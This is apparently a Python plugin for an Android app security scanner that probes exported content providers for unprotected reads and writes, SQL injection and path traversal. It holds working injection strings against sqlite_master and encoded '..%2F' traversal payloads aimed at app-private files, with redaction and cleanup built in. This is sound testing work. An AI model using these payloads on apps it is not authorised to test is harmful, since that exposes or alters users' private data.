from __future__ import annotations

import hashlib
import json
import re

from aecs.device.evidence import is_denied
from aecs.plugins.base import ExploitContext, gate, probe_id
from aecs.proc import Result
from aecs.report.models import Candidate, Component, ComponentType, Finding, Status
from aecs.static.code import CodeIndex
from aecs.static.permissions import for_path

ROW_RE = re.compile(r"^Row: \d+ (.*)$", re.M)
FIELD_SPLIT = re.compile(r", (?=[\w.]+=)")
SQLITE_TABLES = {"android_metadata", "sqlite_sequence", "room_master_table"}
MAX_PATHS = 10
TRAVERSAL_DEPTH = 8


def content_uri(auth: str, path: str) -> str:
    return f"content://{auth}/{path}" if path else f"content://{auth}"


def parse_rows(out: str) -> list[dict[str, str]]:
    rows = []
    for m in ROW_RE.finditer(out):
        row = {}
        for part in FIELD_SPLIT.split(m.group(1)):
            key, _, value = part.partition("=")
            row[key] = value
        rows.append(row)
    return rows


def _shape(value: str) -> str:
    if value == "NULL":
        return "NULL"
    kind = "int" if value.lstrip("-").isdigit() else "str"
    return f"{kind} len={len(value)}"


def redact(rows: list[dict[str, str]]) -> dict:
    return {
        "row_count": len(rows),
        "columns": sorted({k for r in rows for k in r}),
        "sample": [{k: _shape(v) for k, v in r.items()} for r in rows[:3]],
    }


class ProviderPlugin:
    component_type = ComponentType.PROVIDER

    def detect(self, comp: Component, code: CodeIndex) -> list[Candidate]:
        has_code = code.has_class(comp.cls)
        paths = ["", *code.provider_paths(comp.cls, comp.authorities)][:MAX_PATHS]
        sinks = code.sinks(comp.cls) if has_code else set()
        missing = [] if has_code else ["code unavailable: SQLi and path traversal checks skipped"]
        out: list[Candidate] = []
        for auth in comp.authorities:
            out.append(self._cand(comp, "provider-read", auth, paths, "read", missing))
            if "raw_query" in sinks or ("query_builder" in sinks and "strict_builder" not in sinks):
                out.append(self._cand(comp, "provider-sqli", auth, paths, "read"))
            if {"open_file", "uri_path", "new_file"} <= sinks:
                out.append(self._cand(comp, "provider-path-traversal", auth, paths, "read"))
            out.append(self._cand(comp, "provider-write", auth, paths, "write"))
        return out

    def _cand(self, comp: Component, check: str, auth: str, paths: list[str], mode: str,
              extra_notes=()) -> Candidate:
        perms = {p: for_path(comp, p, mode) for p in paths}
        open_paths = [p for p, info in perms.items() if gate(comp, info)[0] is None]
        perm = perms[open_paths[0]] if open_paths else perms[paths[0]]
        status, notes = gate(comp, perm)
        return Candidate(comp, check, perm, params={"authority": auth, "paths": open_paths or paths},
                         notes=[*notes, *extra_notes], final_status=status)

    def exploit(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        handlers = {
            "provider-read": self._read,
            "provider-sqli": self._sqli,
            "provider-path-traversal": self._traversal,
            "provider-write": self._write,
        }
        return handlers[cand.check](cand, ctx)

    def _query(self, ctx: ExploitContext, uri: str, *extra: str) -> Result:
        return ctx.deliver(["content", "query", "--uri", uri, *extra])

    def _uris(self, cand: Candidate) -> list[str]:
        return [content_uri(cand.params["authority"], p) for p in cand.params["paths"]]

    def _read(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        uris = self._uris(cand)
        denied = 0
        for uri in uris:
            r = self._query(ctx, uri)
            if is_denied(r.out + r.err):
                denied += 1
                continue
            rows = parse_rows(r.out)
            if rows:
                ctx.save("rows-redacted.json", json.dumps({"uri": uri, **redact(rows)}, indent=2))
                return ctx.finding(cand, Status.CONFIRMED, [f"{len(rows)} row(s) returned from {uri}"])
        if denied == len(uris):
            return ctx.finding(cand, Status.BLOCKED, ["every query was denied by the system"])
        return ctx.finding(cand, Status.CANDIDATE, ["queries ran but returned no rows"])

    def _sqli(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        notes: list[str] = []
        denied = 0
        uris = self._uris(cand)
        for uri in uris:
            r = self._query(ctx, uri, "--projection", "name FROM sqlite_master--")
            if is_denied(r.out + r.err):
                denied += 1
                continue
            names = {row.get("name") for row in parse_rows(r.out)}
            if names & SQLITE_TABLES:
                ctx.save("sqlite_master-names.txt", "\n".join(sorted(names & SQLITE_TABLES)))
                return ctx.finding(cand, Status.CONFIRMED, [
                    f"projection injection on {uri} returned sqlite_master table names"])
            true_rows = parse_rows(self._query(
                ctx, uri, "--where", "(SELECT count(*) FROM sqlite_master) > 0").out)
            false_rows = parse_rows(self._query(
                ctx, uri, "--where", "(SELECT count(*) FROM sqlite_master) < 0").out)
            if true_rows and not false_rows:
                return ctx.finding(cand, Status.CONFIRMED, [
                    f"boolean subquery on sqlite_master in selection changes results on {uri} "
                    f"({len(true_rows)} vs 0 rows)"])
            if "SQLiteException" in r.out + r.err:
                notes.append(f"SQL error on {uri} with injected projection")
        if denied == len(uris):
            return ctx.finding(cand, Status.BLOCKED, ["every query was denied by the system"])
        return ctx.finding(cand, Status.CANDIDATE, notes or ["injection payloads had no observable effect"])

    def _traversal(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        files = sorted(ctx.evidence.data_snapshot())
        target = next((f for f in files if f.startswith("shared_prefs/")), files[0] if files else None)
        if target is None:
            return ctx.finding(cand, Status.CANDIDATE, ["no file in the app data dir to target"])
        expected = ctx.evidence.read_data_file(target)
        encoded = "..%2F" * TRAVERSAL_DEPTH + f"data%2Fdata%2F{ctx.package}%2F" + target.replace("/", "%2F")
        auth = cand.params["authority"]
        for path in cand.params["paths"]:
            uri = content_uri(auth, f"{path}/{encoded}" if path else encoded)
            r = ctx.deliver(["content", "read", "--uri", uri])
            if expected and r.out == expected:
                ctx.save("traversal.json", json.dumps({
                    "uri": uri, "target": f"/data/data/{ctx.package}/{target}",
                    "bytes": len(expected),
                    "sha256": hashlib.sha256(expected.encode()).hexdigest()}, indent=2))
                return ctx.finding(cand, Status.CONFIRMED, [
                    f"read /data/data/{ctx.package}/{target} through {uri} (contents not saved; sha256 matched)"])
        return ctx.finding(cand, Status.CANDIDATE, ["traversal payloads did not return the target file"])

    def _write(self, cand: Candidate, ctx: ExploitContext) -> Finding:
        if not ctx.options.allow_writes:
            return ctx.finding(cand, Status.CANDIDATE, ["write not attempted; re-run with --allow-writes"])
        for uri in self._uris(cand):
            rows = parse_rows(self._query(ctx, uri).out)
            columns = [c for c in (rows[0] if rows else {}) if c not in ("_id", "id")]
            if not columns:
                continue
            col, marker = columns[0], f"aecs-{probe_id()}"
            r = ctx.deliver(["content", "insert", "--uri", uri, "--bind", f"{col}:s:{marker}"])
            if is_denied(r.out + r.err):
                continue
            where = f"{col}='{marker}'"
            delete = ["content", "delete", "--uri", uri, "--where", where]
            try:
                found = parse_rows(self._query(ctx, uri, "--where", where).out)
            finally:
                ctx.deliver(delete)
            if not found:
                continue
            remaining = parse_rows(self._query(ctx, uri, "--where", where).out)
            if remaining:
                return ctx.finding(cand, Status.CONFIRMED, [
                    f"inserted a marker row in {uri} (column {col}); marker row may remain: "
                    f"delete it manually with: {ctx.executor.replay(delete)}"])
            return ctx.finding(cand, Status.CONFIRMED, [
                f"inserted and removed a marker row in {uri} (column {col})"])
        return ctx.finding(cand, Status.CANDIDATE, [
            "no write confirmed (needs a path that returns rows to learn a column name)"])
